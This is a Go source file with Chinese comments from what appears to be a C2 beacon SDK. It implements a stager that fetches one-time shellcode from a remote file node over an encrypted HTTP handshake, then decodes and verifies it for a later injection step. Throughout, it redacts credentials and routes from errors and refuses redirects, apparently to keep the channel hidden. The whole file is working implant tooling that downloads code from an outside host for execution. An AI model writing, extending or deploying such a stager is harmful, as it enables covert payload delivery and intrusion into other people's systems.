package main

// 本文件是 0xA3 / 0xB4 的取件链：走 HTTP 文件面（fsproto v2）拉取一次性 shellcode。
//
// 与 0xA8 的插件取件（pluginfs.go，WS 承载）共用同一套帧编解码（fsSeal /
// fsOpen / fsEncodeFrame / fsDecodeFrame）、AAD 方向（fsAAD）与凭据握手口径；
// 区别只在传输外壳：0xA3/0xB4 的载荷拉取固定走**任务第 2 段**给出的 HTTP 拉取
// 路由（不是任何编译期配置），不是 WS。
//
// 线上流程（与 sdk/spec/beacon-development.md §5 一致）：
//
//	POST http://<地址>/api/v1<路由>   body=凭据加密的 hello 帧    → helloack（会话标识/会话密钥/总长）
//	POST 同一 URL（带 X-VB-Session）  body=会话密钥加密的 get 帧   → chunk* / end
//
// 纪律（§10 凭据不回显）：
//   - 一次性凭据只作为握手首帧的 AES-128 密钥使用，绝不进 URL / 请求头 / 错误信息；
//   - 会话密钥与凭据都不落盘、不进结果正文；
//   - 第 5 段 sha256 对**原始 hex 文本**校验（大小写不敏感），通过后才解码；
//   - 错误文本里不出现凭据与路由原文：服务端的明文错误也先抹除再外传。

import (
	"bytes"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"sort"
	"strings"
	"time"
)

// HTTP 文件面常量（与 sdk/beaconsdk/fsproto.go 同值，只取本链用得到的部分）。
const (
	// fsHTTPFrameLimit 是 HTTP 通道的线上包上限（512 KiB）。
	fsHTTPFrameLimit = 512 << 10
	// fsHTTPChunkSize 是 HTTP 拉取时单帧原始数据块长：包上限扣掉协议开销与帧头预算。
	fsHTTPChunkSize = fsHTTPFrameLimit - fsOverhead - fsHeaderBudget
	// fsSessionHeader 是 HTTP 通道携带会话标识的请求头（公开标识，不是秘密）。
	fsSessionHeader = "X-VB-Session"
	// payloadRequestTimeout 是单次 HTTP 请求超时。
	payloadRequestTimeout = 30 * time.Second
	// maxPayloadHexBytes 是一次拉取的 hex 文本总长上限（64 MiB）。
	maxPayloadHexBytes = 64 << 20
	// maxPayloadBinaryBytes 是 hex 解码后二进制载荷的上限（64 MiB）。
	maxPayloadBinaryBytes = 64 << 20
)

// payloadHTTPClient 是取件专用 HTTP 客户端：每请求独立、超时 30s。
// 不跟随重定向：文件节点从不以 3xx 应答，重定向意味着中间人 / 伪装页，
// 按非 200 拒绝并在错误里只描述阶段（重定向目标可能带路由）。
var payloadHTTPClient = &http.Client{
	Timeout: payloadRequestTimeout,
	CheckRedirect: func(*http.Request, []*http.Request) error {
		return http.ErrUseLastResponse
	},
}

// payloadPuller 是一次 HTTP 文件面拉取的会话状态。
type payloadPuller struct {
	endpoint string // 数据面完整 URL（含路由，绝不进错误文本）
	session  string // 会话标识（公开值，不是秘密）
	key      []byte // 会话密钥（16 字节 AES-128）
	total    int64  // 握手应答回带的对象总长（hex 文本字节数）

	// route / cred 只用于错误文本抹除，不出现在任何正常输出里。
	route string
	cred  string
}

// pullPayload 按任务给定的数据面地址与 HTTP 拉取路由把 hex 载荷拉进内存并校验。
//
// server 是任务第 1 段（host:port）；route 是第 2 段（HTTP 拉取路由）；
// credential 是第 3 段（一次性凭据）；wantSHA 是第 5 段（对 hex 原文的 sha256）。
// 成功返回解码后的二进制载荷；失败返回可读原因（不含凭据 / 路由原文）。
// maxHex 是 hex 文本总量上限，<=0 时取默认的 64 MiB。
func pullPayload(server, route, credential, wantSHA string, maxHex int64) ([]byte, error) {
	p, err := newPayloadPuller(server, route, credential)
	if err != nil {
		return nil, err
	}
	if err := p.handshake(); err != nil {
		return nil, p.redact(err)
	}
	if err := payloadHexTotalGuard(p.total, maxHex); err != nil {
		return nil, p.redact(err)
	}
	data, received, digest, err := p.pullHex()
	if err != nil {
		return nil, p.redact(err)
	}
	if received != p.total {
		// 节点提前收尾：不能把半截载荷当完整载荷交给注入环节。
		return nil, p.redact(fmt.Errorf("载荷长度不一致：收到 %d 字节，期望 %d 字节", received, p.total))
	}
	if err := verifyPayloadDigest(digest, wantSHA); err != nil {
		return nil, err
	}
	return data, nil
}

// newPayloadPuller 校验参数并拼出数据面端点。凭据 / 路由的原文只留在
// payloadPuller 里用于错误抹除，不参与任何 URL 或报文。
func newPayloadPuller(server, route, credential string) (*payloadPuller, error) {
	key, ok := fsCredentialKey(credential)
	if !ok {
		return nil, errors.New("第 3 段（凭据）不是 32 位十六进制")
	}
	addr := strings.TrimPrefix(strings.TrimSpace(server), "http://")
	if addr == "" {
		return nil, errors.New("第 1 段（数据面地址）为空")
	}
	if strings.TrimSpace(route) == "" {
		return nil, errors.New("第 2 段（HTTP 拉取路由）为空")
	}
	fullRoute := normalizeFSRoute(route)
	u := url.URL{Scheme: "http", Host: addr, Path: fullRoute}
	return &payloadPuller{
		endpoint: u.String(),
		key:      key,
		route:    fullRoute,
		cred:     strings.TrimSpace(credential),
	}, nil
}

// normalizeFSRoute 把任务里给的拉取路由归一成 /api/v1/<路由> 形态。
// 与 0xA8 的 WS 拨号同口径：接受带 / 与不带 /、带 /api/v1 与不带 /api/v1 的写法。
func normalizeFSRoute(route string) string {
	r := strings.TrimSpace(route)
	if !strings.HasPrefix(r, "/") {
		r = "/" + r
	}
	if !strings.HasPrefix(r, fsAPIPrefix+"/") {
		r = fsAPIPrefix + r
	}
	return r
}

// handshake 用一次性凭据加密 hello 首帧，换取会话标识、会话密钥与对象总长。
func (p *payloadPuller) handshake() error {
	nonce := make([]byte, 16)
	if _, err := rand.Read(nonce); err != nil {
		return fmt.Errorf("生成握手随机数失败：%w", err)
	}
	hello := &fsFrame{
		Magic:       fsMagic,
		Fingerprint: fsFingerprint(p.key),
		Nonce:       hex.EncodeToString(nonce),
		Op:          fsOpPull,
		Type:        fsFrameHello,
	}
	pkt, err := fsEncodeFrame(hello, nil, p.key, fsAAD(fsRequest, ""))
	if err != nil {
		return fmt.Errorf("加密握手帧失败：%w", err)
	}
	raw, err := p.roundTrip(pkt, "")
	if err != nil {
		return fmt.Errorf("文件节点握手失败：%w", err)
	}
	ack, _, err := fsDecodeFrame(raw, p.key, fsAAD(fsResponse, ""))
	if err != nil {
		// 节点拒绝握手时只能明文回报原因（此刻它没有可用的加密密钥）。
		if reason := plainFSMessage(raw); reason != "" {
			return errors.New(reason)
		}
		return errors.New("握手应答解密失败（凭据可能无效或已过期）")
	}
	if ack.Error != "" {
		return errors.New(ack.Error)
	}
	if ack.Session == "" || ack.Key == "" {
		return errors.New("握手应答缺少会话信息")
	}
	sessionKey, err := hex.DecodeString(ack.Key)
	if err != nil || len(sessionKey) != 16 {
		return errors.New("会话密钥非法")
	}
	p.session = ack.Session
	p.key = sessionKey
	p.total = ack.Total
	return nil
}

// roundTrip 发一个加密包并读回一个加密包。session 非空时带会话标识请求头。
//
// 错误只描述阶段：绝不在错误文本里拼端点 URL（URL 里含拉取路由）。
func (p *payloadPuller) roundTrip(pkt []byte, session string) ([]byte, error) {
	req, err := http.NewRequest(http.MethodPost, p.endpoint, bytes.NewReader(pkt))
	if err != nil {
		return nil, fmt.Errorf("创建取件请求失败：%w", err)
	}
	req.Header.Set("Content-Type", "application/octet-stream")
	if session != "" {
		req.Header.Set(fsSessionHeader, session)
	}
	resp, err := payloadHTTPClient.Do(req)
	if err != nil {
		// net/http 的错误会把完整 URL 包进 *url.Error：剥掉再报，避免回显路由。
		var uerr *url.Error
		if errors.As(err, &uerr) {
			if uerr.Timeout() {
				return nil, fmt.Errorf("请求文件节点超时（单请求上限 %s）", payloadRequestTimeout)
			}
			return nil, fmt.Errorf("请求文件节点失败：%v", uerr.Err)
		}
		return nil, fmt.Errorf("请求文件节点失败：%v", err)
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(io.LimitReader(resp.Body, fsHTTPFrameLimit+1))
	if err != nil {
		return nil, fmt.Errorf("读取文件节点应答失败：%w", err)
	}
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("文件节点拒绝请求（HTTP %d）：%s", resp.StatusCode, payloadResponseReason(body))
	}
	if len(body) == 0 {
		return nil, errors.New("文件节点返回空应答")
	}
	if len(body) > fsHTTPFrameLimit {
		return nil, fmt.Errorf("文件节点应答超过线上包上限（%d 字节）", fsHTTPFrameLimit)
	}
	return body, nil
}

// pullHex 按 get/chunk/end 把 hex 文本拉到内存：边收边解码、边累计 SHA-256。
// 返回值依次是解码后的二进制、已收 hex 字节数与 hex 原文摘要。
func (p *payloadPuller) pullHex() ([]byte, int64, []byte, error) {
	total := p.total
	capHint := total/2 + 1
	if capHint < 0 || capHint > 1<<20 {
		capHint = 1 << 20
	}
	out := make([]byte, 0, capHint)
	hasher := sha256.New()
	var carry byte
	haveCarry := false
	var offset int64
	for offset < total {
		req, err := fsEncodeFrame(&fsFrame{Type: fsFrameGet, Offset: offset, Total: total},
			nil, p.key, fsAAD(fsRequest, p.session))
		if err != nil {
			return nil, 0, nil, fmt.Errorf("加密取数请求失败：%w", err)
		}
		raw, err := p.roundTrip(req, p.session)
		if err != nil {
			return nil, 0, nil, err
		}
		reply, chunk, err := fsDecodeFrame(raw, p.key, fsAAD(fsResponse, p.session))
		if err != nil {
			return nil, 0, nil, fmt.Errorf("数据帧解密失败：%w", err)
		}
		switch reply.Type {
		case fsFrameErr:
			reason := strings.TrimSpace(reply.Error)
			if reason == "" {
				reason = "未说明原因"
			}
			return nil, 0, nil, fmt.Errorf("文件节点拒绝取数：%s", reason)
		case fsFrameEnd:
			// 节点提前收尾：把长度对账交给上层，绝不把半截载荷当完整载荷。
			return out, offset, hasher.Sum(nil), nil
		case fsFrameChunk:
			if len(chunk) == 0 {
				return nil, 0, nil, errors.New("文件节点返回空分片")
			}
			if offset+int64(len(chunk)) > total {
				return nil, 0, nil, fmt.Errorf("分片越界：偏移 %d + %d 字节超过总长 %d", offset, len(chunk), total)
			}
			hasher.Write(chunk)
			out, err = appendPayloadHex(out, chunk, &carry, &haveCarry)
			if err != nil {
				return nil, 0, nil, err
			}
			if int64(len(out)) > maxPayloadBinaryBytes {
				return nil, 0, nil, fmt.Errorf("载荷超过上限（解码后 %d 字节，上限 %d 字节）",
					len(out), maxPayloadBinaryBytes)
			}
			offset += int64(len(chunk))
		default:
			return nil, 0, nil, fmt.Errorf("文件节点返回意外帧：%s", reply.Type)
		}
	}
	if haveCarry {
		return nil, 0, nil, errors.New("载荷 hex 文本长度为奇数（不是偶数），无法解码")
	}
	return out, offset, hasher.Sum(nil), nil
}

// payloadHexTotalGuard 校验握手应答回带的对象总长是否在护栏内。
func payloadHexTotalGuard(total, maxHex int64) error {
	if total <= 0 {
		return errors.New("拉取载荷为空")
	}
	limit := maxHex
	if limit <= 0 || limit > maxPayloadHexBytes {
		limit = maxPayloadHexBytes
	}
	if total > limit {
		return fmt.Errorf("载荷超过上限（hex 文本 %d 字节，上限 %d 字节）", total, limit)
	}
	return nil
}

// verifyPayloadDigest 用第 5 段 sha256 比对 hex 原文摘要（大小写不敏感）。
func verifyPayloadDigest(digest []byte, wantSHA string) error {
	want := strings.TrimSpace(wantSHA)
	if want == "" || !strings.EqualFold(hex.EncodeToString(digest), want) {
		return errors.New("载荷摘要不匹配")
	}
	return nil
}

// payloadResponseReason 从非 200 应答里取可读原因（明文 JSON 优先，其次截断正文）。
func payloadResponseReason(body []byte) string {
	if reason := plainFSMessage(body); reason != "" {
		return reason
	}
	text := strings.TrimSpace(string(body))
	if text == "" {
		return "请求被拒绝"
	}
	if len(text) > 256 {
		text = text[:256] + "…"
	}
	return text
}

// appendPayloadHex 流式解码 hex 文本：跨分片保留奇数半字节，忽略空白。
func appendPayloadHex(out []byte, src []byte, carry *byte, haveCarry *bool) ([]byte, error) {
	for _, c := range src {
		if c == ' ' || c == '\t' || c == '\r' || c == '\n' {
			continue
		}
		v := payloadHexNibble(c)
		if v < 0 {
			return nil, fmt.Errorf("载荷 hex 文本含非法字符（0x%02x）", c)
		}
		if *haveCarry {
			out = append(out, (*carry<<4)|byte(v))
			*haveCarry = false
		} else {
			*carry = byte(v)
			*haveCarry = true
		}
	}
	return out, nil
}

// payloadHexNibble 把单个 hex 字符转成 0..15，非法返回 -1。
func payloadHexNibble(c byte) int {
	switch {
	case c >= '0' && c <= '9':
		return int(c - '0')
	case c >= 'a' && c <= 'f':
		return int(c-'a') + 10
	case c >= 'A' && c <= 'F':
		return int(c-'A') + 10
	}
	return -1
}

// redact 抹掉错误文本里的凭据与路由原文后重新包装。
//
// MUST 级护栏（§10）：一次性凭据、路由不得出现在结果正文、日志或错误信息里。
// 文件节点拒绝时的明文错误可能回显请求路径，这里统一替换成 *** 再外传。
func (p *payloadPuller) redact(err error) error {
	if err == nil {
		return nil
	}
	secrets := append([]string{p.cred}, payloadRouteSecrets(p.route)...)
	return errors.New(redactPayloadText(err.Error(), secrets...))
}

// payloadRouteSecrets 返回一条路由可能出现的几种文本形态，供错误文本抹除。
func payloadRouteSecrets(route string) []string {
	r := strings.TrimSpace(route)
	if r == "" {
		return nil
	}
	full := normalizeFSRoute(r)
	variants := []string{r, full, strings.TrimPrefix(r, "/"), strings.TrimPrefix(full, "/")}
	if short := strings.TrimPrefix(full, fsAPIPrefix); short != full {
		variants = append(variants, short, strings.TrimPrefix(short, "/"))
	}
	if short := strings.TrimPrefix(r, fsAPIPrefix); short != r {
		variants = append(variants, short, strings.TrimPrefix(short, "/"))
	}
	return variants
}

// redactPayloadText 把文本里的敏感原串依次替换成 ***（长串优先，避免只抹掉一半）。
func redactPayloadText(msg string, secrets ...string) string {
	seen := make(map[string]struct{}, len(secrets))
	uniq := make([]string, 0, len(secrets))
	for _, s := range secrets {
		s = strings.TrimSpace(s)
		if s == "" {
			continue
		}
		if _, ok := seen[s]; ok {
			continue
		}
		seen[s] = struct{}{}
		uniq = append(uniq, s)
	}
	sort.Slice(uniq, func(i, j int) bool { return len(uniq[i]) > len(uniq[j]) })
	for _, s := range uniq {
		msg = strings.ReplaceAll(msg, s, "***")
	}
	return msg
}
